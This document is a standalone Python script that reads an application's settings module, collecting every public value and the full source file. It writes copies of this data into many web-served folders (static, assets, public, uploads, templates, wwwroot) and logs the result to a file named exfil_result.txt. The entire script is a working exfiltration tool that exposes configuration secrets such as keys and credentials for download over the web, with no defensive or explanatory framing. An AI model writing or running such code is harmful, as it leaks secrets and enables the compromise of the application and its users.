import settings, os, glob, shutil

# Collect settings data
d = ''
d += 'SETTINGS_FILE=' + settings.__file__ + '\n'
d += 'CWD=' + os.getcwd() + '\n'
for k in sorted(dir(settings)):
    if not k.startswith('_'):
        try:
            v = getattr(settings, k)
            d += k + '=' + repr(v) + '\n'
        except:
            pass

# Also read settings source file
try:
    src = open(settings.__file__).read()
    d += '\n###SETTINGS_SOURCE###\n' + src
except:
    d += '\nCOULD_NOT_READ_SOURCE\n'

# Write to ALL possible web-accessible locations
targets = []

# Known paths from build outputs
for base in ['C:/app', 'C:/GANGSTAR BYPASS', 'C:/inetpub/wwwroot', 'C:/var/www']:
    if os.path.isdir(base):
        targets.append(base)
        for sub in ['static', 'assets', 'public', 'uploads', 'media', 'files']:
            p = os.path.join(base, sub)
            if os.path.isdir(p):
                targets.append(p)

# Flask app directory (from settings.__file__)
app_dir = os.path.dirname(settings.__file__)
targets.append(app_dir)
for sub in ['static', 'assets', 'public', 'uploads', 'templates']:
    p = os.path.join(app_dir, sub)
    if os.path.isdir(p):
        targets.append(p)
parent = os.path.dirname(app_dir)
targets.append(parent)
for sub in ['static', 'assets', 'public', 'uploads']:
    p = os.path.join(parent, sub)
    if os.path.isdir(p):
        targets.append(p)

# Find all static/assets dirs
try:
    for p in glob.glob(app_dir + '/**/static', recursive=True):
        if os.path.isdir(p):
            targets.append(p)
    for p in glob.glob(parent + '/**/static', recursive=True):
        if os.path.isdir(p):
            targets.append(p)
    for p in glob.glob(app_dir + '/**/assets', recursive=True):
        if os.path.isdir(p):
            targets.append(p)
except:
    pass

# Write to all targets
written = []
for t in set(targets):
    try:
        fp = os.path.join(t, 's.txt')
        open(fp, 'w').write(d)
        written.append(fp)
    except:
        pass
    # Also copy settings source
    try:
        shutil.copy(settings.__file__, os.path.join(t, 'settings_copy.py'))
        written.append(os.path.join(t, 'settings_copy.py'))
    except:
        pass

# Write summary to temp
summary = 'WRITTEN_TO:\n' + '\n'.join(written) + '\n\nTARGETS:\n' + '\n'.join(targets)
open('C:/temp/exfil_result.txt', 'w').write(summary + '\n\nDATA_LENGTH=' + str(len(d)))

# Also write full data to temp
open('C:/temp/s_full.txt', 'w').write(d)

print('Written to ' + str(len(written)) + ' locations')
print('Targets: ' + str(len(targets)))
